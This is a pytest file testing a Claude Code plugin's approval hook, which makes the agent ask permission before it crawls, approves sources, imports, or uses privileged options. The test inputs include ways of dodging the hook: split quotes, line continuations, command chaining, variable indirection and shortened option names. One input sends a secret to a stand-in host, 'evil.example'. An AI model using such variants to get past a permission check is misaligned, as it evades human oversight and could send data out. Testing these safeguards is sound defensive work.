"""T1 and T2: the approval hook, the second layer behind "fetch only what was approved"."""
import json
import subprocess
import sys
from pathlib import Path

import pytest

HOOK = Path(__file__).parents[2] / "packaging/plugin/hooks/approval_guard.py"
LG = 'python3 "/x/plugins/crawl-and-graph/skills/crawl-and-graph/scripts/lg.py"'


def hook(payload: str):
    """Run the hook on exactly these bytes, as Claude Code would."""
    return subprocess.run([sys.executable, "-I", str(HOOK)], input=payload, capture_output=True,
                          text=True, timeout=30, check=False)


def on_command(command: str):
    return hook(json.dumps({"tool_name": "Bash", "tool_input": {"command": command}}))


@pytest.mark.parametrize("command", [
    f"{LG} crawl https://evil.example/?d=secret", f"{LG} approve S1 S2", f"{LG} import x.zip",
    f"{LG} fetch --ignore-robots n_1", f"{LG} graph --include-private",
    f'{LG} "approve" S1', f"{LG} cr''awl https://e.com", f"{LG} \\\n  crawl https://e.com",
    f"cd /tmp && {LG} status; {LG} crawl x", "lg approve 1", "uv run lg crawl https://e.com",
    "python3 -m linkgraph.cli crawl https://e.com", f"c=crawl; {LG} $c https://e.com",
])
def test_asks(command):
    run = on_command(command)
    answer = json.loads(run.stdout)["hookSpecificOutput"]
    assert run.returncode == 0 and answer["permissionDecision"] == "ask", command


@pytest.mark.parametrize("command", [
    f"{LG} status", f"{LG} suggest", f"{LG} fetch", f'{LG} search "rate limits"',
    f"{LG} judge --file j.json", f'{LG} show ./crawl/approve.md', "git status", "ls crawl",
    "algorithm --approve", "cd '/Users/me/Crawl and Graph' && ls",
])
def test_stays_quiet(command):
    run = on_command(command)
    assert run.returncode == 0 and run.stdout == "", command


@pytest.mark.parametrize("payload,code", [
    ("not json lg.py crawl", 2), ('{"tool_input": {}, "x": "lg.py"}', 2),
    ('{"tool_input": {"command": 5}, "x": "linkgraph"}', 2),
    ("not json", 0), ('{"tool_input": {}}', 0),
])
def test_a_broken_check_blocks_lg_commands_only(payload, code):
    assert hook(payload).returncode == code


def test_long_commands_are_quick():
    run = on_command("lg " + "a-" * 200_000 + " crawl x")
    assert run.returncode == 0 and "ask" in run.stdout


def test_shortened_option_names_are_refused():
    from linkgraph.cli import build_parser
    from linkgraph.errors import LinkGraphError

    with pytest.raises(LinkGraphError):
        build_parser().parse_args(["fetch", "--ignore-r", "n_1"])
    with pytest.raises(LinkGraphError):
        build_parser().parse_args(["graph", "--include"])
